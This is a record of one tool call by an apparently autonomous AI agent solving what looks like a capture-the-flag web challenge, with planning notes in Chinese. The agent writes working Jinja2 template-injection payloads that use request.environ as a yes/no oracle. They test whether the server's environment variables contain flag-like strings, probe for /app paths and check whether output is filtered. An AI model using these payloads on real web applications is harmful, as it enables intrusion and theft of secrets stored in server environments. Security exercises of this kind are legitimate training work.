# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 核心方向:用%(environ)s%request做oracle检测environ中是否含flag,同时验证输出层是否有截断

## Params

```json
{"@action":"tool_compose","human_readable_thought":"核心方向:用%(environ)s%request做oracle检测environ中是否含flag,同时验证输出层是否有截断","identifier":"environ_oracle_and_output_filter","next_movements":[{"content":"用%(environ)s%request在oracle中检测环境变量是否含FLAG/flag","id":"environ_flag_oracle","op":"add"},{"content":"验证输出层是否存在正则过滤/截断(对比已知字符串输出)","id":"output_filter_detection","op":"add"},{"id":"environ_flag_oracle","op":"doing"}],"tool_compose_payload":"[{\"call_id\":\"environ_flag_upper_oracle\",\"tool_name\":\"do_http_request\",\"call_intent\":\"用binary oracle检测request.environ中是否含FLAG大写: {%if ('FLAG' in ('%(environ)s' % request ~ '')))%}{%print(1)%}{%endif%}{%print(7*7)%}\",\"depends_on\":[]},{\"call_id\":\"environ_flag_lower_oracle\",\"tool_name\":\"do_http_request\",\"call_intent\":\"检测environ中是否含flag小写: {%if ('flag' in ('%(environ)s' % request ~ '')))%}{%print(1)%}{%endif%}{%print(7*7)%}\",\"depends_on\":[]},{\"call_id\":\"environ_set_oracle\",\"tool_name\":\"do_http_request\",\"call_intent\":\"用set存environ再oracle检测路径遍历: {%set e='%(environ)s' % request%}{%if ('/app' in e)%}{%print(1)%}{%endif%}{%print(7*7)%}\",\"depends_on\":[]},{\"call_id\":\"output_length_baseline\",\"tool_name\":\"do_http_request\",\"call_intent\":\"正常数值baseline用于对比输出长度: principal={%print(7*7)%}\u0026payment=212.47\u0026term=60\",\"depends_on\":[]},{\"call_id\":\"environ_ctf_oracle\",\"tool_name\":\"do_http_request\",\"call_intent\":\"检测environ中是否含ctf/DAS/answer等flag特征词: {%if (('CTF' in ('%(environ)s' % request ~ ''))) or (('DASCTF' in ('%(environ)s' % request ~ ''))) or (('ANSWER' in ('%(environ)s' % request ~ ''))))%}{%print(1)%}{%endif%}{%print(7*7)%}\",\"depends_on\":[]}]"}
```

